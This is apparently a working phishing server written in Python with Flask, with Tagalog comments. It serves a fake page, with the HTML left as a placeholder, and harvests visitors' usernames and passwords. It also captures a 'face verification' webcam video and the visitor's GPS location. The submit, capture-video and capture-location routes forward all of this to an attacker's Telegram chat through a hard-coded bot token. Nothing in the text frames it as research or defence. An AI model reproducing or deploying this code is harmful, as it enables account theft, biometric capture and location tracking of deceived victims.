import os
import base64
import tempfile
import requests
import subprocess
from flask import Flask, request, render_template_string, jsonify

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)

def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": ADMIN_ID, "text": text, "parse_mode": "Markdown"}, timeout=5)
    except: pass

def send_video(file_path):
    try:
        with open(file_path, 'rb') as f:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", 
                          data={"chat_id": ADMIN_ID, "caption": "🎥 Face Verification Video (5s)"}, files={"video": f}, timeout=40)
    except Exception as e:
        print(f"Video error: {e}")

FAKE_PAGE = """
... (HTML CODE MO, WALANG BABAGUHIN DITO, I-COPY MO LANG YUNG NASA BABA) ...
"""

# --- ITO ANG MGA ROUTES ---
@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    if 'username' in data and 'password' in data:
        msg = f"🔐 **New Login Attempt**\n\n👤 **Username:** `{data.get('username')}`\n🔑 **Password:** `{data.get('password')}`"
    else:
        msg = f"✅ **System Notification**\n\n{data.get('status', 'User verified.')}"
    send_msg(msg)
    return jsonify({'status': 'ok'})

@app.route('/capture-video', methods=['POST'])
def capture_video():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    vid_data = data.get('data')
    
    if vid_data:
        try:
            # Save as webm
            with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as tmp:
                tmp.write(base64.b64decode(vid_data))
                tmp_webm = tmp.name
            
            # Try converting to mp4
            tmp_mp4 = tmp_webm.replace('.webm', '.mp4')
            conversion_success = False
            
            try:
                subprocess.run(['ffmpeg', '-y', '-i', tmp_webm, '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', '28', '-c:a', 'aac', tmp_mp4], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
                if os.path.exists(tmp_mp4) and os.path.getsize(tmp_mp4) > 0:
                    conversion_success = True
            except Exception as e:
                print(f"Conversion failed: {e}")

            # Send Video (MP4 if success, WebM if failed)
            if conversion_success:
                send_video(tmp_mp4)
            else:
                print("Sending as WebM fallback...")
                send_video(tmp_webm)
            
            # Cleanup
            if os.path.exists(tmp_webm): os.unlink(tmp_webm)
            if os.path.exists(tmp_mp4): os.unlink(tmp_mp4)
            
        except Exception as e:
            print(f"Video error: {e}")
    return jsonify({'status': 'ok'})

@app.route('/capture-location', methods=['POST'])
def capture_location():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    try:
        lat, lon = data.get('lat'), data.get('lon')
        map_link = f"https://www.google.com/maps?q={lat},{lon}"
        send_msg(f"📍 **User Location**\n[Open in Google Maps]({map_link})")
    except: pass
    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)